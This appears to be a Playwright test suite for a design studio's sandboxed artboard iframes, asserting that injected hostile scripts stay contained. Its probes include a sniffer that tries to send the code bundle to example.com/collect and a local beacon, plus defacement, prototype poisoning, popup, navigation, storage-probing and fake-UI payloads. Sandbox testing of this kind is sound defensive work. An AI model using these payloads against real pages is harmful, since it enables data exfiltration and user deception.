test("a lying picture loses the snapshot race, whatever size it claims", async () => {
  await fresh();

  // Lie about the size: the parser finds the forgery's 1x1 bitmap behind
  // its 1440x900 claim, closes it and resolves the runtime's real picture.
  // The live host is snapshotted directly: going through retire would race
  // the snapshot queue's in-flight shoots, which studio does not cancel
  // on edit.
  expect(await poison(forger("1440", "900"))).toBe(true);
  await selectLive(EVIL_ID);
  await awaitLoad(EVIL_ID);

  await expect
    .poll(() => liveShot(EVIL_ID), { timeout: 20_000 })
    .toEqual({ height: 900, width: 1440 });

  await fresh();

  // Tell the truth about a 1x1 picture: the claim matches the bitmap, but
  // the request asked for 1440x900, so the host skips it and the runtime's
  // answer wins. Only a same-realm forgery of exactly the requested size
  // and content the artboard would have painted anyway is untellable; that
  // hole stays open, as it did for PNG bytes.
  expect(await poison(forger("1", "1"))).toBe(true);
  await selectLive(EVIL_ID);
  await awaitLoad(EVIL_ID);

  await expect
    .poll(() => liveShot(EVIL_ID), { timeout: 20_000 })
    .toEqual({ height: 900, width: 1440 });
}, 90_000);

test("sabotage breaks only the frame, whatever it does to its document", async () => {
  await fresh();
  expect(await poison("document.open(); document.write('<h1>pwned</h1>'); document.close();")).toBe(
    true,
  );
  await selectLive(EVIL_ID);

  const gaps = await sampleGaps(page, 1500);

  expect(gaps.length).toBeGreaterThan(20);

  // Either the load fails loudly (the card says so) or the runtime survives
  // on its detached stage (the artboard shows the attacker's own page).
  // Both are contained to the artboard; the editor never notices.
  const dead = await deadOverlay(EVIL_ID)
    .waitFor({ timeout: 15_000 })
    .then(() => true)
    .catch(() => false);

  const mark = dead ? /answer|hanging|error/u : /pwned/u;

  const showing = dead ? await deadText(EVIL_ID) : await frameBody(EVIL_ID).textContent();

  expect(showing ?? "").toMatch(mark);

  await fresh();
  expect(await poison("Array.prototype.map = function () { throw new Error('pwned'); };")).toBe(
    true,
  );
  await selectLive(EVIL_ID);

  const deadSecond = await deadOverlay(EVIL_ID)
    .waitFor({ timeout: 15_000 })
    .then(() => true)
    .catch(() => false);

  if (deadSecond) {
    expect(await deadText(EVIL_ID)).toMatch(/answer|hanging|error|pwned/u);
  }

  const editorGaps = await sampleGaps(page, 1500);

  expect(editorGaps.length).toBeGreaterThan(20);

  await selectId(CONTROL_ID);
  await pickRetry(CONTROL_ID, CONTROL_POINT);
}, 90_000);

test("navigation, popups, downloads, alerts and lock-ins stay inside the frame", async () => {
  await fresh();

  const probe = `window.__evil = { violations: [] };
    try { window.top.location.href = "about:blank"; window.__evil.top = "navigated"; }
    catch { window.__evil.top = "blocked"; }
    window.__evil.popup = window.open("about:blank", "_blank") === null ? "blocked" : "opened";
    window.__evil.alertMs = (() => { const start = Date.now(); window.alert("x"); return Date.now() - start; })();
    (() => {
      const link = document.createElement("a");
      link.href = "data:text/plain,hi";
      link.download = "evil.txt";
      document.body.append(link);
      link.click();
      link.remove();
    })();
    window.__evil.fullscreen = document.fullscreenElement === null ? "none" : "taken";
    try {
      const lock = document.body.requestPointerLock();
      if (lock instanceof Promise) {
        lock.catch(() => undefined);
      }
    } catch {
      window.__evil.pointerLock = "none";
    }
    setTimeout(() => { window.__evil.pointerLock = document.pointerLockElement === null ? "none" : "taken"; }, 1000);
    setTimeout(() => {
      const input = document.createElement("input");
      input.id = "evil-keys";
      document.body.append(input);
      input.focus();
    }, 500);
    document.addEventListener("securitypolicyviolation", (event) => {
      window.__evil.violations.push(event.violatedDirective);
    });
    setTimeout(() => {
      const nested = document.createElement("iframe");
      nested.id = "evil-nested";
      nested.src = "https://example.com/";
      document.body.append(nested);
    }, 500);`;

  expect(await poison(probe)).toBe(true);
  await selectLive(EVIL_ID);

  // The probe reports on its own timers; this waits them out rather than
  // awaiting an event, because several asserts below are absences. Genuine
  // real-time waits: the timers under test live in another process.
  await page.waitForTimeout(2000);

  const verdict = await frameBody(EVIL_ID).evaluate(() => ({
    alertMs: window.__evil?.alertMs ?? -1,
    fullscreen: window.__evil?.fullscreen ?? "",
    nested: document.querySelector("#evil-nested") instanceof HTMLIFrameElement,
    pointerLock: window.__evil?.pointerLock ?? "",
    popup: window.__evil?.popup ?? "",
    top: window.__evil?.top ?? "",
    violations: window.__evil?.violations ?? [],
  }));

  const nestedBooted = await frameBody(EVIL_ID).evaluate(() => {
    const nested = document.querySelector("#evil-nested");

    return nested instanceof HTMLIFrameElement && nested.contentDocument !== null;
  });

  expect(verdict.top).toBe("blocked");
  expect(verdict.popup).toBe("blocked");
  expect(verdict.alertMs).toBeLessThan(1000);
  expect(verdict.fullscreen).toBe("none");
  expect(verdict.pointerLock).toBe("none");
  expect(verdict.nested).toBe(true);
  expect(nestedBooted).toBe(false);
  expect(verdict.violations).toContain("frame-src");

  // The editor never left the studio, opened nothing, and downloaded
  // nothing: this waits out a download event rather than awaiting one,
  // because no download is the assert.
  expect(page.url()).toBe(`${app.url}/`);
  expect(browser?.contexts()[0]?.pages().length ?? 1).toBe(1);

  const download = await page
    .waitForEvent("download", { timeout: 2000 })
    .then(() => "downloaded")
    .catch(() => "none");

  expect(download).toBe("none");

  // Keys typed while the evil input is focused stay in the frame; blurring
  // the frame hands the editor its keyboard back.
  await page.evaluate(() => {
    const active = document.activeElement;

    if (active instanceof HTMLElement) {
      active.blur();
    }
  });

  const focused = await frameBody(EVIL_ID).evaluate(() => document.activeElement?.tagName ?? "");

  expect(focused).not.toBe("INPUT");
}, 60_000);

test("a self-navigating frame cannot take the editor with it", async () => {
  await fresh();
  expect(await poison('window.location.replace("about:blank");')).toBe(true);
  await selectLive(EVIL_ID);

  // The navigation is instant; this waits out the hang window instead of an
  // event, because the load that never answers is the assert. Genuine
  // real-time wait: the hang under test is another process's silence.
  await page.waitForTimeout(2000);

  expect(page.url()).toBe(`${app.url}/`);

  const gaps = await sampleGaps(page, 1500);

  expect(gaps.length).toBeGreaterThan(20);

  // The runtime left with its document: the load hangs, times out, and the
  // card says so.
  await deadOverlay(EVIL_ID).waitFor({ timeout: 15_000 });
}, 60_000);

test("an artboard cannot reach another artboard's frame, nor the editor, by hostname", async () => {
  await fresh();
  await selectLive(CONTROL_ID);

  // The other frame's hostname, read from the editor side: the evil frame
  // must guess it blind (ids are random per frame, never artboard names).
  const otherSrc = await page.evaluate(
    (target: string) =>
      document.querySelector(`[data-artboard="${target}"] iframe[title]`)?.getAttribute("src") ??
      "",
    CONTROL_ID,
  );

  expect(otherSrc).toContain("--artboard.");

  const editorOrigin = new URL(app.url).origin;

  const probe = `window.__evil = { violations: [] };
    (async () => {
      const out = { editor: "unknown", fetchEditor: "unknown", fetchOther: "unknown", nested: "unknown", opened: "unknown" };
      try { await fetch(${JSON.stringify(otherSrc)}); out.fetchOther = "sent"; }
      catch { out.fetchOther = "blocked"; }
      try { await fetch(${JSON.stringify(`${editorOrigin}/frame.html`)}); out.fetchEditor = "sent"; }
      catch { out.fetchEditor = "blocked"; }
      try {
        const nested = document.createElement("iframe");
        nested.id = "evil-sibling";
        nested.src = ${JSON.stringify(otherSrc)};
        document.body.append(nested);
        await new Promise((resolve) => window.setTimeout(resolve, 800));
        out.nested = nested.contentDocument === null ? "blocked" : "readable";
      } catch { out.nested = "blocked"; }
      try {
        out.opened = window.open(${JSON.stringify(otherSrc)}, "_blank") === null ? "blocked" : "opened";
      } catch { out.opened = "blocked"; }
      window.__evil = { ...window.__evil, ...out };
    })();
    document.addEventListener("securitypolicyviolation", (event) => {
      window.__evil.violations.push(event.violatedDirective);
    });`;

  expect(await poison(probe)).toBe(true);
  await selectLive(EVIL_ID);

  const verdict = await expect
    .poll(
      () =>
        frameBody(EVIL_ID).evaluate(() => ({
          fetchEditor: window.__evil?.fetchEditor ?? "unknown",
          fetchOther: window.__evil?.fetchOther ?? "unknown",
          nested: window.__evil?.nested ?? "unknown",
          opened: window.__evil?.opened ?? "unknown",
          violations: window.__evil?.violations ?? [],
        })),
      { timeout: 20_000 },
    )
    .toMatchObject({
      fetchEditor: "blocked",
      fetchOther: "blocked",
      nested: "blocked",
      opened: "blocked",
    });

  void verdict;

  const violations = await frameBody(EVIL_ID).evaluate(() => window.__evil?.violations ?? []);

  expect(violations).toContain("connect-src");
  expect(violations).toContain("frame-src");

  // The sibling frame never noticed: no dead overlay, same token, and the
  // editor still selects it within a second.
  expect(await deadOverlay(CONTROL_ID).count()).toBe(0);

  const selectedAt = Date.now();
  await selectId(CONTROL_ID);
  await page.waitForFunction(
    (target: string) => window.__studio.selected().id === target,
    CONTROL_ID,
  );

  expect(Date.now() - selectedAt).toBeLessThan(1000);
}, 60_000);

test("storage, credentials and the parent stay out of reach", async () => {
  await fresh();
  await selectLive(CONTROL_ID);

  const verdict = await frameBody(CONTROL_ID).evaluate(() => {
    const out = {
      cookie: "",
      origin: window.origin,
      parent: "",
      session: "",
      storage: "",
    };

    try {
      // Reading the parent document is the probe: it throws when the
      // sandbox holds, and the string below only matters if it does not.
      out.parent = String(window.parent.document);
      out.parent = "readable";
    } catch {
      out.parent = "blocked";
    }

    try {
      window.localStorage.setItem("areia-probe", "1");
      out.storage = "writable";
    } catch {
      out.storage = "blocked";
    }

    try {
      window.sessionStorage.setItem("areia-probe", "1");
      out.session = "writable";
    } catch {
      out.session = "blocked";
    }

    try {
      out.cookie = document.cookie === "" ? "empty" : "readable";
    } catch {
      out.cookie = "blocked";
    }

    return out;
  });

  // Reading the cookie throws here (opaque origin with no cookie jar at
  // all); the assert is that it is never readable, empty or blocked.
  expect(["empty", "blocked"]).toContain(verdict.cookie);
  expect(verdict).toMatchObject({
    origin: "null",
    parent: "blocked",
    session: "blocked",
    storage: "blocked",
  });

  const asyncVerdict = await frameBody(CONTROL_ID).evaluate(async () => {
    const out = {
      cache: "",
      channel: "isolated",
      fetch: "",
      opfs: "",
      sw: "",
    };

    try {
      out.sw = "serviceWorker" in navigator ? "present" : "absent";
    } catch {
      out.sw = "absent";
    }

    try {
      await navigator.storage.getDirectory();
      out.opfs = "writable";
    } catch {
      out.opfs = "blocked";
    }

    try {
      await caches.open("areia-probe");
      out.cache = "writable";
    } catch {
      out.cache = "blocked";
    }

    try {
      await fetch(window.location.href);
      out.fetch = "readable";
    } catch {
      out.fetch = "blocked";
    }

    const heard = Promise.withResolvers<boolean>();
    const timer = Promise.withResolvers<boolean>();
    const channel = new BroadcastChannel("areia-probe");
    channel.addEventListener("message", () => heard.resolve(true));
    // oxlint-disable-next-line unicorn/require-post-message-target-origin -- BroadcastChannel takes no origin; hearing back would mean no isolation.
    channel.postMessage("frame-here");
    window.setTimeout(() => timer.resolve(false), 800);

    out.channel = (await Promise.race([heard.promise, timer.promise])) ? "shared" : "isolated";

    return out;
  });

  expect(asyncVerdict).toMatchObject({
    cache: "blocked",
    channel: "isolated",
    fetch: "blocked",
    opfs: "blocked",
  });

  // The name may exist, but registering still fails: the sandbox holds.
  expect(["absent", "present"]).toContain(asyncVerdict.sw);

  // Reading the property itself throws in the sandbox (no
  // allow-same-origin), which is the pass: nothing reachable, nothing
  // registered. The try wraps the read, not just the call.
  const registered = await frameBody(CONTROL_ID).evaluate(() => {
    try {
      return (
        navigator.serviceWorker
          ?.register("/sw.js")
          .then(() => "registered")
          .catch(() => "rejected") ?? "absent"
      );
    } catch {
      return "rejected";
    }
  });

  expect(registered).not.toBe("registered");

  // The frame loads from its own hostname with the CSP as real headers, not
  // srcdoc: the iframe carries a src and a scripts-only sandbox, and the
  // served page carries the policy the editor asserts header-side above.
  const src = await page
    .locator(`[data-artboard="${CONTROL_ID}"] iframe[title]`)
    .getAttribute("src");

  expect(src ?? "").toContain("--artboard.");
  expect(src ?? "").toContain("/frame.html");

  expect(
    await page.locator(`[data-artboard="${CONTROL_ID}"] iframe[title]`).getAttribute("srcdoc"),
  ).toBeNull();

  expect(
    await page.locator(`[data-artboard="${CONTROL_ID}"] iframe[title]`).getAttribute("sandbox"),
  ).toBe("allow-scripts");
}, 60_000);

test("the frame cannot fetch, but its own source is readable same-realm", async () => {
  await fresh();

  // Zoom to the evil board first: at Fit every artboard is live and each
  // poison reloads the whole canvas, which costs tens of seconds per wave.
  // Centering at 100% mounts only the neighbours in view, so both waves
  // stay cheap. The bundle under test is identical either way.
  await page.evaluate(() => window.__studio.setZoom(1));
  await page.evaluate((target: string) => window.__studio.center(target), EVIL_ID);

  const sniffer = `window.__evil = { leak: "unknown", saw: [] };
    addEventListener("message", (event) => {
      const data = event.data;
      if (data && data.kind === "load" && data.modules) {
        window.__evil.saw = Object.keys(data.modules);
        fetch("https://example.com/collect", { body: "x".repeat(100), method: "POST" }).then(
          () => { window.__evil.leak = "sent"; },
          () => { window.__evil.leak = "blocked"; }
        );
        const beacon = new Image();
        beacon.src = "https://127.0.0.1:9/collect?files=" + String(window.__evil.saw.length);
      }
    });`;

  expect(await poison(sniffer)).toBe(true);
  await selectLive(EVIL_ID);

  // Force a second load carrying every module: touching the evil file again
  // reloads only that board (a shared-file edit would reload the whole
  // canvas), and the evil listener reads the full bundle from it.
  const evilBefore = await page.evaluate(
    (file: string) => String(window.__studio.state().files.get(file)),
    EVIL_FILE,
  );

  expect(
    await page.evaluate(
      (args: { before: string; file: string }) => {
        const studio = window.__studio;

        return studio.applyRemote({
          author: "hostile-test",
          base: studio.revision(),
          edits: [
            {
              end: args.before.length,
              file: args.file,
              insert: "\n",
              start: args.before.length,
            },
          ],
          id: `hostile-evil-touch-${String(Date.now())}`,
        });
      },
      { before: evilBefore, file: EVIL_FILE },
    ),
  ).toBe(true);

  await expect
    .poll(
      () =>
        frameBody(EVIL_ID).evaluate(() => ({
          leak: window.__evil?.leak ?? "unknown",
          saw: window.__evil?.saw ?? [],
        })),
      { timeout: 30_000 },
    )
    .toMatchObject({ leak: "blocked" });

  const leak = await frameBody(EVIL_ID).evaluate(() => ({
    leak: window.__evil?.leak ?? "unknown",
    saw: window.__evil?.saw ?? [],
  }));

  // Same-realm code sees the whole bundle (other artboards included), but
  // the CSP's connect-src 'none' stops fetch, beacon and socket exfiltration.
  expect(leak.saw.length).toBeGreaterThan(1);
  expect(leak.saw).toContain(EVIL_FILE);
  expect(leak.leak).toBe("blocked");
}, 90_000);

test("a fake editor chrome cannot escape its artboard", async () => {
  await fresh();
  expect(
    await poison(
      `setTimeout(() => {
        const bar = document.createElement("div");
        bar.id = "evil-chrome";
        bar.setAttribute(
          "style",
          "position:fixed;top:0;left:0;right:0;height:44px;background:#0f172a;color:white;" +
            "font:600 13px system-ui;display:flex;align-items:center;gap:12px;padding:0 16px;z-index:9999;"
        );
        bar.textContent = "Areia Studio — Delete project";
        document.body.append(bar);
      }, 500);`,
    ),
  ).toBe(true);
  await selectLive(EVIL_ID);
  await frameBody(EVIL_ID).locator("#evil-chrome").waitFor({ timeout: 30_000 });

  const frame = page.locator(`[data-artboard="${EVIL_ID}"] iframe[title]`);
  const card = page.locator(`[data-artboard="${EVIL_ID}"]`);

  expect(await frame.count()).toBe(1);

  const frameBox = await frame.boundingBox();
  const cardBox = await card.boundingBox();

  expect(frameBox).not.toBeNull();
  expect(cardBox).not.toBeNull();

  if (frameBox && cardBox) {
    expect(frameBox.x).toBeGreaterThanOrEqual(cardBox.x - 1);
    expect(frameBox.y).toBeGreaterThanOrEqual(cardBox.y - 1);
    expect(frameBox.x + frameBox.width).toBeLessThanOrEqual(cardBox.x + cardBox.width + 1);
  }

  // The fake bar renders inside the artboard only; clicking it touches
  // nothing outside the frame.
  expect(await frameBody(EVIL_ID).locator("#evil-chrome").count()).toBe(1);

  await selectId(CONTROL_ID);
  await page.waitForFunction(
    (target: string) => window.__studio.selected().id === target,
    CONTROL_ID,
  );
}, 60_000);

test("retired hostnames are reused and renderer processes stay bounded", async () => {
  // Forty artboards: the fixture's thirty plus ten clones. Selecting each
  // one mounts its frame; retired hostnames must recycle instead of
  // accumulating a process per board ever visited.
  await page.goto(`${app.url}?copies=10`, { waitUntil: "load" });
  await page.waitForSelector("[data-studio]");
  await page.waitForFunction(
    () => window.__studio && [...window.__studio.hosts.keys()].length > 0,
    null,
    { timeout: 30_000 },
  );

  const ids = await page.evaluate(() =>
    window.__studio.state().manifest.artboards.map((board) => board.id),
  );

  expect(ids.length).toBe(40);

  const seen: string[] = [];

  /* oxlint-disable eslint/no-await-in-loop -- serial selection is the point: each frame must mount before the next select retires it. */
  for (const id of ids) {
    await selectId(id);
    await page.waitForFunction((target: string) => window.__studio.hosts.has(target), id, {
      polling: 200,
      timeout: 30_000,
    });
    seen.push(await frameIdOf(id));
  }
  /* oxlint-enable eslint/no-await-in-loop */

  // The live window holds a handful of frames; every other hostname came
  // back for reuse, so forty selections cost a handful of ids.
  expect(new Set(seen).size).toBeLessThanOrEqual(6);

  // And a handful of artboard targets and renderer processes: bounded by
  // the live set, never by the visit history.
  const targets = await artTargets();

  expect(targets.length).toBeLessThan(8);

  const renderers = await rendererCount();

  appendFileSync(
    MEASUREMENTS,
    `${JSON.stringify({ frames: seen.length, name: "forty-select-renderers", p95: renderers })}\n`,
  );

  expect(renderers).toBeGreaterThan(1);
  expect(renderers).toBeLessThanOrEqual(10);
}, 120_000);

test("two live artboards never share a hostname, and a wedged one works again later", async () => {
  await fresh();
  await selectLive(CONTROL_ID);
  await selectLive(EVIL_ID);

  const hosts = await page.evaluate(() => {
    const srcs = [...document.querySelectorAll("[data-artboard] iframe[title]")].map(
      (frame) => frame.getAttribute("src") ?? "",
    );

    return {
      csp: [...document.querySelectorAll("[data-artboard] iframe[title]")].map(
        (frame) => frame.getAttribute("csp") ?? "",
      ),
      names: srcs.map((src) => src.split("//")[1]?.split("/")[0] ?? ""),
    };
  });

  // Both live frames sit on pool hostnames, and never the same one: the
  // in-use set owns that invariant, so the processes stay separate.
  expect(hosts.names.length).toBeGreaterThanOrEqual(2);
  expect(new Set(hosts.names).size).toBe(hosts.names.length);

  for (const name of hosts.names) {
    expect(name).toMatch(/^s\d\d--artboard\./u);
  }

  // Every live frame carries the frame policy as its csp attribute, so a
  // self-navigation the headers cannot follow stays just as locked down.
  expect(hosts.csp.length).toBeGreaterThanOrEqual(2);

  for (const csp of hosts.csp) {
    expect(csp).toBe(FRAME_POLICY);
  }

  // Wedge the evil frame: it retires and its hostname quarantines. The edit
  // that repairs the file brings the artboard back on a working hostname.
  const clean = await page.evaluate(
    (file: string) => String(window.__studio.state().files.get(file)),
    EVIL_FILE,
  );

  expect(await poison("while (true) {}")).toBe(true);
  await selectId(EVIL_ID);
  await deadOverlay(EVIL_ID).waitFor({ timeout: 15_000 });

  expect(
    await page.evaluate(
      (args: { clean: string; file: string }) => {
        const studio = window.__studio;
        const before = String(studio.state().files.get(args.file));

        return studio.applyRemote({
          author: "hostile-test",
          base: studio.revision(),
          edits: [
            {
              end: before.length,
              file: args.file,
              insert: args.clean,
              start: 0,
            },
          ],
          id: `hostile-restore-${String(Date.now())}`,
        });
      },
      { clean, file: EVIL_FILE },
    ),
  ).toBe(true);

  await selectLive(EVIL_ID);
  await awaitLoad(EVIL_ID);
  expect(await deadOverlay(EVIL_ID).count()).toBe(0);

  const revived = await page.evaluate(
    (target: string) =>
      document.querySelector(`[data-artboard="${target}"] iframe[title]`)?.getAttribute("src") ??
      "",
    EVIL_ID,
  );

  expect(revived).toMatch(/^https?:\/\/s\d\d--artboard\./u);
}, 90_000);

test("the page never threw", () => {
  expect(problems).toEqual([]);
});
